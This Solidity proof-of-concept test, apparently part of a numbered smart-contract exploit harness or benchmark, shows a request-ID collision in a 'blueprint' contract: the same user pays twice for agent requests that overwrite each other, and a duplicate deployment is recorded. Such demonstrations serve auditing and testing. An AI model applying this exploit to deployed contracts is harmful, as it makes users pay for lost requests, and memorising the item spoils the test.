// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L04_r2 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    string private constant BASE64_PROPOSAL = "proposal";

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundUser(address user) private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _create(address user, string memory url) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(
            projectId, BASE64_PROPOSAL, address(0), url, address(mockToken)
        );
    }

    function exploit() internal override {
        address user = address(0xBEEF);
        address attacker = workerAddress;

        _victim(user);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _configurePayment();
        _fundUser(user);

        uint256 balBefore = mockToken.balanceOf(user);

        // First paid agent request
        bytes32 req1 = _create(user, "url1");

        // Reset project deployment state so the same projectId can be reused
        vm.prank(user);
        blueprint.upgradeProject(projectId);

        // Second paid agent request in the same block, same projectId + base64Proposal
        bytes32 req2 = _create(user, "url2");

        assertEq(req1, req2, "requestID collision not observed");
        assertEq(mockToken.balanceOf(user), balBefore - 2 * COST, "user did not pay twice");

        // Only one request exists; the first is overwritten
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, req2);

        (, , bytes32[] memory ids) = blueprint.getProjectInfo(projectId);
        assertEq(ids.length, 2, "duplicate deployment id not recorded");
        assertEq(ids[0], ids[1], "deployment ids differ");
    }
}
